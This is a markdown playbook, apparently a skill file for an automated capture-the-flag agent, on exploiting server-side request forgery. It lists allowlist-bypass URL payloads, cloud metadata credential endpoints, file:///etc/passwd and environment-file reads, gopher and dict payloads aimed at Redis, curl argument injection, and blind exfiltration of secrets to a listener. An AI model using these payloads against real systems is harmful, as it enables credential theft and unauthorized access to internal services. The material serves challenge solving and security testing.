---
id: web/ssrf
title: Server-Side Request Forgery (SSRF) & Internal Reachability
domain: web
tags: [ssrf, curl, gopher, file, dict, metadata, 169.254.169.254, redirect, dns-rebinding, internal-scan]
triggers: [url, fetch, webhook, image, import, proxy, redirect, preview, callback, http://, remote]
summary: Confirm SSRF, bypass URL allowlists, reach internal services and cloud metadata, and escalate via gopher/file/dict.
---
# Server-Side Request Forgery (SSRF) & Internal Reachability

## 1. Confirm SSRF
Look for URL-like parameters (`url`, `uri`, `link`, `src`, `image`, `webhook`, `callback`, `proxy`, `feed`, `next`, `host`, `port`).
- Point to a listener you control inside the challenge network or a unique external hostname if egress exists:
```bash
python3 -m http.server 8000   # run in a separate shell if available
curl -sk "$T/fetch?url=http://<your-ip>:8000/ping"
```
- If no listener, test timing: `http://10.255.255.1:81/` (slow timeout) vs `http://127.0.0.1:80/` (fast/connection refused).
- Compare error messages: "connection refused" vs "invalid URL" vs "blocked".

## 2. Reach Internal Targets
- Localhost: `http://127.0.0.1:<port>/`, `http://localhost:<port>/`, `http://[::1]:<port>/`, `http://0.0.0.0:<port>/`.
- Discover internal ports quickly with Python concurrency (small range, low concurrency to avoid bans) or by feeding the SSRF a `dict://127.0.0.1:<port>/` probe.
- Common internal services: Redis 6379, MySQL 3306, PostgreSQL 5432, MongoDB 27017, Elasticsearch 9200, Docker API 2375/2376, Kubelet 10250/10255, etcd 2379, Consul 8500, Jenkins 8080, internal admin panels.

## 3. Cloud Metadata Endpoints (also see cloud/metadata-ssrf-chains)
- AWS: `http://169.254.169.254/latest/meta-data/` and IMDSv2 token via `PUT /latest/api/token` (header `X-aws-ec2-metadata-token`).
- GCP: `http://metadata.google.internal/computeMetadata/v1/` with header `Metadata-Flavor: Google`.
- Azure: `http://169.254.169.254/metadata/instance?api-version=2021-02-01` with header `Metadata: true`.
- Alibaba: `http://100.100.100.200/latest/meta-data/`.
- Read `iam/security-credentials/`, `identity`, `user-data`, env vars, and service-account tokens.

## 4. Bypass URL Allowlists
Try, in order:
```text
http://127.0.0.1:80
http://2130706433:80          # decimal IP
http://0x7f000001:80          # hex IP
http://0177.0.0.1:80          # octal IP
http://127.1:80
http://[::ffff:127.0.0.1]:80
http://127.0.0.1.nip.io:80    # DNS wildcard
http://localtest.me:80
http://<allowed-host>@127.0.0.1:80
http://127.0.0.1:80#@allowed.com
```
- Open redirect on an allowed host: `http://allowed/redirect?next=http://127.0.0.1:8080/`.
- DNS rebinding if the resolver is weak and multiple requests occur.
- Header injection if URL is passed to curl without `--`: `url=http://x -H ...` (argument injection).

## 5. Non-HTTP Schemes
- `file:///etc/passwd`, `file:///proc/self/environ`, `file:///flag`.
- `gopher://127.0.0.1:6379/_...` to speak Redis/HTTP/FastCGI raw; URL-encode CRLF (`%0d%0a`).
- `dict://127.0.0.1:6379/info`, `ftp://`, `ldap://`, `jar:`, `expect://`.
- If only scheme allowlist `http/https`, use redirects or DNS to internal IP.

## 6. Blind SSRF & Flag Extraction
- If response body is not returned, use error-based exfil (URL with secret in path to your listener), time-based, or store-and-read via internal service (e.g., write to Redis/DB then read from app).
- Check `Host`/`X-Forwarded-For` based SSRF and `Referer` fetchers.
- Save discovered internal endpoints and metadata creds to `facts.jsonl` immediately.

## Pitfalls
- Do not scan wide port ranges; target common ports first and keep concurrency low.
- Metadata endpoints often require specific headers/methods; `curl` without them returns 400/403.
- A filtered "blocked" response may still indicate SSRF if the block is application-level; try encodings and redirects.
